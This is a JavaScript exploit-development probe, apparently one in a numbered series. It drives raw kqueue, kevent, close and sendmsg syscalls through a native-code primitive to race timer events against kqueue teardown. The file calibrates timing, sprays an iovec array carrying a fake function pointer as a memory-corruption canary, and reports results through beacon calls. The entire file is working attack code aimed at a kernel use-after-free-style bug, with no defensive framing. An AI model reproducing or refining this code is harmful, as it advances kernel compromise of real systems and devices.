// probe377 — EVFILT -15: proven probe372 burst + persistent iovec canary.
//
// probe376 proved a perfectly constant fire time is WORSE (pollD=5): the whole
// burst lands in one HPET tick and can miss close entirely. probe372's uniform
// calibration (a=1897) intentionally SPREADS the fire times over ~1.6 ms, and
// that boot reached 64/64. So use that exact burst, add a two-poll diagnostic,
// then a canary burst that holds a 112-byte iovec array live across the drain.
//
// R0  kqA, kqC1, kqC2, kq3, kqD, socketpair
// R1  SO_SNDBUF=1K, SO_SNDTIMEO=200ms, fill the pair
// R2  uniform calibration on kqA, close            -> a
// R3  burst1 (spread) + close + arm kqD
// R4  poll1   R5 poll2                              <- diagnostic
// R6  canary 1: burst2 + close + blocking sendmsg
// R7  canary 2: burst3 + close + blocking sendmsg
const SYS = { kqueue: 362, kevent: 363, close: 6, clock_gettime: 232, socketpair: 135, setsockopt: 105, sendto: 133, sendmsg: 28 };
const CLOCK_MONOTONIC = 4;
const K = 1200, M = 64, BASE_NS = 100000, CAL_NS = 200000;
const P377_SOL_SOCKET = 0xffff, P377_SO_SNDBUF = 0x1001, P377_SO_SNDTIMEO = 0x1005, P377_MSG_DONTWAIT = 0x80;
const T_FUNC = 0xffffffffdeadbeefn;
const CANCEL = ((1n << 64n) - T_FUNC + 1n) & 0xffffffffffffffffn;
let ch = 0, tsArr = 0, chOri = 0, evbuf = 0, tsLong = 0, clk0 = 0, clk1 = 0;
let sv = 0, iov = 0, msg = 0, sndbuf = 0, timeo = 0;
let kqA = -1, kqC1 = -1, kqC2 = -1, kq3 = -1, kqD = -1, sv0 = -1, sv1 = -1;
let aNs = 1000, calOk = -1, calArm = -2, calCls = -2;
let arm1 = -2, cls1 = -2, armD = -2, nev1 = -2, nev2 = -2;
let arm2 = -2, cls2 = -2, sm2 = -2, e2 = -1;
let arm3 = -2, cls3 = -2, sm3 = -2, e3 = -1;
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;
}
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillkev(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function fillCalib() {
  for (let i = 0; i < K; i++) setTs(tsArr + i * 16, 0, frac64(CAL_NS));
  fillkev(ch, K, 0x1000, 0);
  for (let i = 0; i < K; i++) write64(ch + i * 0x20 + 0x10, tsArr + i * 16);
}
function fillBurst() {
  const a = Math.max(1, Math.round(aNs));
  for (let i = 0; i < K; i++) {
    let d = BASE_NS + (K - 1 - i) * a;
    if (d > 900000000) d = 900000000;
    setTs(tsArr + i * 16, 0, frac64(d));
  }
  for (let i = 0; i < K; i++) {
    const b = ch + i * 0x20;
    write64(b, BigInt(0x1000 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsArr + i * 16);
    write64(b + 0x18, 0n);
  }
}
function buildIov() {
  for (let j = 0; j < 7; j++) { write64(iov + j * 16, 0n); write64(iov + j * 16 + 8, 0n); }
  write64(iov + 0 * 16, ch);       write64(iov + 0 * 16 + 8, CANCEL);
  write64(iov + 5 * 16, ch);       write64(iov + 5 * 16 + 8, T_FUNC);
  write64(iov + 6 * 16, ch);       write64(iov + 6 * 16 + 8, 0n);
  write64(msg + 0x00, 0n); write32(msg + 0x08, 0);
  write64(msg + 0x10, iov); write64(msg + 0x18, 7n);
  write64(msg + 0x20, 0n); write32(msg + 0x28, 0); write32(msg + 0x2c, 0);
}
function canaryRun(t, kq) {
  fillBurst(); buildIov();
  return [
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kq, ch, K, 0, 0, 0], tag: 'armC' },
    { rax: SYS.close, address: t.syscall_wrapper, args: [kq], tag: 'closeC' },
    { rax: SYS.sendmsg, address: t.syscall_wrapper, args: [sv0, msg, 0], tag: 'sendmsg' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_prepare() {
  ch = malloc(K * 0x20);
  tsArr = malloc(K * 16);
  chOri = malloc(M * 0x20);
  evbuf = malloc(M * 0x20);
  tsLong = malloc(16); clk0 = malloc(16); clk1 = malloc(16);
  sv = malloc(8); iov = malloc(112); msg = malloc(0x30);
  sndbuf = malloc(8); timeo = malloc(16);
  write32(sndbuf, 1024);
  write64(timeo, 0n); write64(timeo + 8, 200000n);
  setTs(tsLong, 99, 0n);
  globalThis.POC_ROUNDS = 8;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqA' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqC1' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqC2' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kq3' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqD' },
    { rax: SYS.socketpair, address: t.syscall_wrapper, args: [1, 1, 0, sv], tag: 'socketpair' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    const plan = [
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P377_SOL_SOCKET, P377_SO_SNDBUF, sndbuf, 4], tag: 'sndbuf' },
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P377_SOL_SOCKET, P377_SO_SNDTIMEO, timeo, 16], tag: 'sndtimeo' }];
    for (let i = 0; i < 8; i++) plan.push({ rax: SYS.sendto, address: t.syscall_wrapper, args: [sv0, ch, 4096, P377_MSG_DONTWAIT, 0, 0], tag: 'fill' + i });
    plan.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return plan;
  }
  if (R === 2) {
    fillCalib();
    return [
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk0], tag: 'clk0' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, ch, K, 0, 0, 0], tag: 'calArm' },
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk1], tag: 'clk1' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqA], tag: 'calClose' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 3) {
    fillBurst(); fillkev(chOri, M, 0x7000, tsLong);
    return [
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqC1, ch, K, 0, 0, 0], tag: 'arm1' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqC1], tag: 'close1' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, chOri, M, 0, 0, 0], tag: 'armD' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 4) return [
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, 0, 0, evbuf, M, 0], tag: 'poll1' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 5) return [
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, 0, 0, evbuf, M, 0], tag: 'poll2' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 6) return canaryRun(t, kqC2);
  return canaryRun(t, kq3);
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  if (R === 0) {
    kqA = num(v[1]); kqC1 = num(v[2]); kqC2 = num(v[3]); kq3 = num(v[4]); kqD = num(v[5]);
    try { sv0 = read_uint32(read_memory(sv, 4, 's'), 0); sv1 = read_uint32(read_memory(sv + 4, 4, 's'), 0); } catch (x) {}
    return false;
  }
  if (R === 1) { beacon('P377S', `sv=${sv0},${sv1}`); return false; }
  if (R === 2) {
    calArm = num(v[2]); calCls = num(v[4]);
    try {
      const s0 = Number(BigInt.asUintN(64, read64(clk0)));
      const n0 = Number(BigInt.asUintN(64, read64(clk0 + 8)));
      const s1t = Number(BigInt.asUintN(64, read64(clk1)));
      const n1 = Number(BigInt.asUintN(64, read64(clk1 + 8)));
      const dt = (s1t - s0) * 1e9 + (n1 - n0);
      if (dt > 0 && dt < 1e9) { aNs = dt / K; calOk = 1; } else { calOk = 0; }
    } catch (x) { calOk = -1; }
    beacon('P377CAL', `arm=${calArm}|close=${calCls}|ok=${calOk}|a=${aNs.toFixed(2)}ns`);
    return false;
  }
  if (R === 3) {
    arm1 = num(v[1]); cls1 = num(v[2]); armD = num(v[3]);
    beacon('P377B', `kq=${kqA},${kqC1},${kqC2},${kq3},${kqD}|a=${aNs.toFixed(1)}|arm1=${arm1}|close1=${cls1}|armD=${armD}`);
    return false;
  }
  if (R === 4) { nev1 = num(v[1]); beacon('P377P1', `n=${nev1}`); return false; }
  if (R === 5) { nev2 = num(v[1]); beacon('P377P2', `n=${nev2}`); return false; }
  if (R === 6) {
    arm2 = num(v[1]); cls2 = num(v[2]); sm2 = num(v[3]);
    const ep = v[4]; if (ep !== null && ep !== undefined) e2 = errnoAt(ep);
    beacon('P377C1', `arm=${arm2}|close=${cls2}|send=${sm2}|errno=${e2}`);
    return false;
  }
  arm3 = num(v[1]); cls3 = num(v[2]); sm3 = num(v[3]);
  const ep = v[4]; if (ep !== null && ep !== undefined) e3 = errnoAt(ep);
  beacon('P377C2', `arm=${arm3}|close=${cls3}|send=${sm3}|errno=${e3}`);
  return false;
}
function poc_finish() {
  beacon('P377', `kq=${kqA},${kqC1},${kqC2},${kq3},${kqD}|cal=${calOk}|a=${aNs.toFixed(1)}ns|burst1=${arm1},${cls1},${armD}|poll=${nev1}/${nev2}|c1=${sm2}/${e2}|c2=${sm3}/${e3}`);
}
